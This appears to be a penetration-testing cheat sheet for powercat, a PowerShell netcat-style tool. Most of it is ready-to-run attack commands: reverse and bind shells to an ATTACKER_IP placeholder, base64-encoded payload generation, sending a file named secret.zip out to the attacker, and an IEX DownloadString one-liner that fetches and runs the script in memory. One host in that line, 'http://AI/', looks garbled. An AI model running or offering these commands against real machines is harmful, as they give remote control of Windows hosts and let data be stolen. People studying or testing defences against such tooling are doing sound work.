# Introduction

+ powercat is a PowerShell "netcat" equivalent, bundled as one script (`powercat.ps1`) that runs entirely on Windows targets — no compiler needed.
+ Supports reverse/bind shells over TCP, UDP, and SSL/TLS channels, plus encoded payload generation.
+ Runs on Windows targets only (PowerShell 2.0+); the attacker side is typically any netcat-compatible listener.

# Commands

1. **Start a listener on the attacker side (Kali/nc):**
```bash
$ nc -lvp 4444
```

2. **Spawn a reverse shell from a Windows target:**
```powershell
PS C:\> powercat -c ATTACKER_IP -p 4444 -e cmd.exe
PS C:\> powercat -c ATTACKER_IP -p 4444 -ep
```
+ Plain cmd.exe I/O, or `-ep` for a fully in-memory PowerShell session.

3. **Bind shell server on the Windows target:**
```powershell
PS C:\> powercat -l -p 4444 -e cmd.exe
```
+ Connect with `nc TARGET_IP 4444`.

4. **Generate an encoded payload to run without the script on disk:**
```powershell
PS C:\> powercat -c ATTACKER_IP -p 4444 -e cmd.exe -ge
```
+ `-ge` prints a base64 blob for `powershell -e <blob>` (execute one-liner).

5. **Simple file "transfer" / relay two connections:**
```powershell
PS C:\> powercat -c ATTACKER_IP -p 4444 -i C:\Users\Public\secret.zip
PS C:\> powercat -l -p 8000 -r tcp:10.0.0.5:445
```

## Options

+ `-c host` / `-p port` — connect out (client); `-l` puts it in listener mode.
+ `-e cmd` — execute a program (reverse/bind shell); `-ep` for a PowerShell session.
+ `-ge` / `-g` — generate encoded / payload script for clean execution.
+ `-i file` — send file contents; `-of file` — receive to file; `-udp` for UDP mode.
+ `-t timeout` — connection timeout in seconds; `-ssl` for a TLS-wrapped channel.

## Notes

+ Get the script from github.com/besimorhino/powercat — import on Windows: `Import-Module .\powercat.ps1`, then call it like a cmdlet.
+ Kali: `apt install powercat`; Arch: `yay -S powercat` (AUR) — but you usually only need the .ps1 inline on the Windows target.
+ Target must allow script execution: run `powershell -nop -c "IEX(New-Object Net.WebClient).DownloadString('http://AI/powercat.ps1'); powercat -c ... -p ... -e cmd"`.
+ Under Constrained Language Mode (CLM) on hardened Windows targets, powercat may break — consider Nishang's `Invoke-PowerShellTcp` instead.
